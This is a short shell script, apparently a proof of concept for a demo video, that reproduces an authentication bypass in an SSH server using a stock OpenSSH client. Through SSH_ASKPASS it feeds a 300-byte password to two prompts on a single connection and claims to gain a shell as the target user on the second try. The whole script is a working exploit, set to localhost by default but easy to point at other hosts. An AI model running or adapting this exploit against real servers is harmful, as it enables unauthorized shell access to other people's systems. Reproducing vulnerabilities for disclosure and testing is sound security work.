#!/bin/sh
# Client-only reproduction of CVE-2026-123158 with a stock OpenSSH client
# (>= 8.4 for SSH_ASKPASS_REQUIRE) — no Python needed. Handy for the demo
# video: the terminal shows "Permission denied, please try again." for
# attempt #1 and then lands a shell as victim on attempt #2.
#
# The trick: NumberOfPasswordPrompts=2 keeps ONE connection open for both
# attempts; SSH_ASKPASS feeds a 300-byte password to every prompt.
set -eu

PORT="${1:-2222}"
USER="${2:-victim}"
WORKDIR=$(mktemp -d)
trap 'rm -rf "$WORKDIR"' EXIT

printf '#!/bin/sh\nprintf "A%%.0s" $(seq 300)\n' > "$WORKDIR/askpass.sh"
chmod +x "$WORKDIR/askpass.sh"

echo "[*] exploiting 127.0.0.1:$PORT as $USER (2 attempts, one connection, 300B password)..."
SSH_ASKPASS="$WORKDIR/askpass.sh" SSH_ASKPASS_REQUIRE=force ssh -p "$PORT" \
    -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
    -o PubkeyAuthentication=no -o PreferredAuthentications=password \
    -o NumberOfPasswordPrompts=2 "$USER@127.0.0.1" id < /dev/null
